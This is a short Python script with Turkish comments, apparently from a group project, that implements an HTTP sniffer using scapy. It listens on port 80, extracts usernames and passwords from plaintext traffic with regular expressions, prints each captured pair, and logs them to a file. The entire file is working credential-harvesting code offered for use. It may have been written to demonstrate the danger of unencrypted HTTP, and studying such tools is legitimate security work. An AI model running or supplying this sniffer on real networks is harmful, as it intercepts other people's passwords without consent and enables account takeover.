# sniffer.py - DOĞRU VERSİYON (Kişi 4 bunu kullanmalı)
from scapy.all import sniff, TCP, Raw
import re
import threading
from datetime import datetime

class HTTPSniffer:
    def __init__(self):
        self.stop_event = threading.Event()
        self.captured_data = []
    
    def packet_callback(self, packet):
        if packet.haslayer(Raw) and packet.haslayer(TCP):
            if packet[TCP].dport == 80 or packet[TCP].sport == 80:
                try:
                    data = packet[Raw].load.decode('utf-8', errors='ignore')
                    
                    user_match = re.search(r'username[=:]\s*([^&\s]+)', data, re.IGNORECASE)
                    pass_match = re.search(r'password[=:]\s*([^&\s]+)', data, re.IGNORECASE)
                    
                    if user_match or pass_match:
                        user = user_match.group(1) if user_match else "?"
                        pwd = pass_match.group(1) if pass_match else "?"
                        
                        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                        
                        print(f"\n[!] ŞİFRE YAKALANDI! {timestamp}")
                        print(f"    Kullanıcı: {user}")
                        print(f"    Şifre: {pwd}")
                        
                        self.captured_data.append({'user': user, 'pwd': pwd, 'time': timestamp})
                        
                        with open("captured_logs.txt", "a") as f:
                            f.write(f"[{timestamp}] User: {user} Pass: {pwd}\n")
                except:
                    pass
    
    def start(self):
        print("[+] HTTP Sniffer başlatıldı. Port 80 dinleniyor...")
        sniff(filter="tcp port 80", prn=self.packet_callback, store=0,
              stop_filter=lambda x: self.stop_event.is_set())
    
    def stop(self):
        self.stop_event.set()
        print("[+] Sniffer durduruldu")
    
    def get_captured_data(self):
        return self.captured_data


if __name__ == "__main__":
    s = HTTPSniffer()
    try:
        s.start()
    except KeyboardInterrupt:
        s.stop()